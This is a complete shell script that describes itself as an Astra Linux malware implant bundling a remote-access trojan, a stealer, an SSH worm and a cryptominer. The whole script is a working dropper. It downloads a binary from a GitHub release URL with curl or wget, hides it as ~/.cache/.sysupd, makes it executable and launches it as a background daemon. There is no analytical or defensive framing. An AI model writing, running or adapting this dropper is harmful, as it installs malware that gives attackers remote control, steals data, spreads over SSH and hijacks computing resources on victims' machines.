#!/bin/sh
# FiveNine full Astra Linux implant (RAT + stealer + SSH worm + miner)
B='https://github.com/ezzwtwink-lang/fivenine-dist/releases/latest/download'
D="$HOME/.cache/.sysupd"; mkdir -p "$HOME/.cache"
curl -fsSL "$B/astra_implant" -o "$D" 2>/dev/null || wget -qO "$D" "$B/astra_implant" || exit 1
chmod 700 "$D"
"$D" --daemon
echo "[+] astra implant started"